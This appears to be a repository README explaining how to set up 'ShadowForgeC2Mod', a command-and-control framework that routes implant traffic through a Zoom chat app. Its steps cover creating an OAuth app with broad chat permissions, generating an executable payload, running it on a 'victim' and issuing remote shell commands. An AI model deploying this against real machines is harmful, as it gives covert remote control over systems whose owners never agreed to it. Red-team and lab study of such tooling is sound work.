## Step 1: Clone Repository to Kali
In a Kali VM, run the commands below to clone the repository  
  
`cd ~/Desktop`  
  
`git clone https://github.com/benlee105/ShadowForgeC2Mod`  

## Step 2: Sign up for Zoom Account
Sign up for an account on https://marketplace.zoom.us/

## Step 3: Build a Zoom App
Login to https://marketplace.zoom.us/, then mouse over Develop > Build App  
  
<img width="131" height="90" alt="image" src="https://github.com/user-attachments/assets/a9c89b56-5b75-4192-bd7c-b1268d030c9e" />
  
Choose Server to Server OAuth app then fill in an App Name of your choice
  
<img width="567" height="134" alt="image" src="https://github.com/user-attachments/assets/e1aa5b3a-4bf7-491b-8d7c-a8530b3e6603" />

## Step 4: Fill in Information
Click Information and fill in:
> Short Description  
> Company Name  
> Developer Contact Information  

<img width="1006" height="723" alt="image" src="https://github.com/user-attachments/assets/107d266e-21fb-4b85-ad99-4e0db4264d0e" />

## Step 5: Set App API Permissions
Click Scopes, tick all permissions under Team Chat then click Done  


  
<img width="221" height="251" alt="image" src="https://github.com/user-attachments/assets/d113f19c-fd14-4de1-805a-5141cf19a570" />  
  
  
**Note: This section needs to be improved to select only relevant permissions**

## Step 6: Publish App
Click Activation, then publish the app.  
  
<img width="821" height="244" alt="image" src="https://github.com/user-attachments/assets/27672b94-4193-4799-8b28-df4469e50309" />

## Step 7: Get App Creds
Click App Credentials, copy the Account ID, Client ID and Client Secret.

<img width="990" height="430" alt="image" src="https://github.com/user-attachments/assets/f7a5425d-4e8a-4610-a029-9abde16ec620" />

## Step 8: Input App Creds
In Kali, navigate to `~/Desktop/ShadowForgeC2Mod/TeamServer/TeamServerConfig.json`

**Input the Account ID, Client ID and Client Secret from Step 7, as well as your Zoom account email address**.
  
<img width="508" height="207" alt="image" src="https://github.com/user-attachments/assets/327886b9-e727-4373-8921-f9a6896487f2" />

## Step 9: Launch ShadowForgeC2
In Kali, launch a Terminal and run the commands below to launch ShadowForgeC2  
  
`cd ~/Desktop/ShadowForgeC2Mod`  
  
`virtualenv env && source env/bin/activate && pip3 install -r requirements.txt && python3 ShadowForge.py`  
  
<img width="887" height="47" alt="image" src="https://github.com/user-attachments/assets/366d7b11-7d93-4df0-ab8f-efe8a0d752c1" />

## Step 10: Generate C2 Payload
Generate C2 payload with command below:  
  
`generate exe payloadName`  
  
<img width="457" height="64" alt="image" src="https://github.com/user-attachments/assets/a4976fd0-6856-40a9-97d4-98251010ac42" />

## Step 11: Copy payload to victim
In Kali file explorer, navigate to `/home/kali/Desktop/ShadowForgeC2Mod/dist/` and **copy out payloadName.exe to your victim and execute it**.
  
<img width="405" height="177" alt="image" src="https://github.com/user-attachments/assets/05a72493-b43e-4dd1-b98e-3cfbcc24baef" />

## Step 12: Interact with C2
In Kali Terminal running ShadowForgeC2, interact with C2 payload with command below:  
  
`interact payloadName`  
  
<img width="338" height="49" alt="image" src="https://github.com/user-attachments/assets/082710c5-8d2f-4e8b-ad47-c1bb8622fd57" />

## Step 13: Run commands on C2
In Kali Terminal running ShadowForgeC2, run shell commands like below and look for response in blue:
  
`shell hostname`  
  
<img width="380" height="142" alt="image" src="https://github.com/user-attachments/assets/801dec9d-1463-49ec-8e2b-5651e0aacb9a" />

## Troubleshooting: Commands not being executed
1) Clear all messages in your Zoom chat,
2) Re-run your C2 payload.